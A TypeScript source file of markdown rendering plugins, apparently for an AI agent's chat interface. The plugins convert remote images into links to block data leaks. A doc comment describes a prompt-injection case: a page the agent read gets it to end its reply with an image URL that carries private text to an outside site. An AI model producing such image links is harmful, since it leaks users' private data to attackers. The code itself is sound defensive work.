import { defaultRehypePlugins } from 'streamdown'
import { rehypeHeadingIds } from './markdown-heading-ids'
import { rehypeLiteralTags } from './markdown-html'
import { isLocalFileLink, rehypeLocalFileLinks } from './markdown-local-links'
import { rehypeTableLinkUrls } from './markdown-table-link-urls'

interface MarkdownNode {
  type: string
  tagName?: string
  value?: string
  properties?: Record<string, unknown>
  children?: MarkdownNode[]
}

/**
 * A path on this computer: the agent server or the extension answers it.
 * `//host/x.png` names another computer. URL parsers drop tabs and newlines
 * and may read `\` as `/`, so those spellings count too.
 */
function isLocalPicture(src: string): boolean {
  return /^\/(?![/\\])/.test(src.replace(/[\t\n\r]/g, ''))
}

function pictureAsLink(node: MarkdownNode, insideLink: boolean): MarkdownNode {
  const src = String(node.properties?.src ?? '')
  const label = String(node.properties?.alt ?? '').trim() || src
  const text: MarkdownNode = { type: 'text', value: label }
  if (insideLink) return text
  return {
    type: 'element',
    tagName: 'a',
    properties: { href: src },
    children: [text],
  }
}

function replaceRemotePictures(node: MarkdownNode, insideLink: boolean): void {
  if (!node.children) return
  node.children = node.children
    // `<source srcset>` inside `<picture>` loads a picture as well.
    .filter((child) => child.tagName !== 'source')
    .map((child) => {
      if (child.tagName !== 'img') {
        replaceRemotePictures(
          child,
          insideLink || child.tagName === 'a' || isLocalFileLink(child),
        )
        return child
      }
      const src = child.properties?.src
      if (!src || isLocalPicture(String(src))) return child
      return pictureAsLink(child, insideLink)
    })
}

/**
 * Turns pictures from the internet into links. A picture is fetched as soon as
 * it is drawn, so a page the agent read could have it end its reply with
 * `![](https://site/?d=<private text>)` and receive that text without a click.
 * A link asks before it opens.
 */
export function rehypeRemotePicturesAsLinks() {
  return (tree: MarkdownNode) => replaceRemotePictures(tree, false)
}

/**
 * Our two edits on the source run before Streamdown's plugins: harmless raw
 * HTML stays HTML while other tags become text, and local file links keep
 * their path through the sanitizer. Then Streamdown's plugins, then the
 * picture rule after raw HTML is parsed.
 */
export const SAFE_REHYPE_PLUGINS = [
  rehypeLocalFileLinks,
  rehypeLiteralTags,
  ...Object.values(defaultRehypePlugins),
  rehypeHeadingIds,
  rehypeTableLinkUrls,
  rehypeRemotePicturesAsLinks,
]
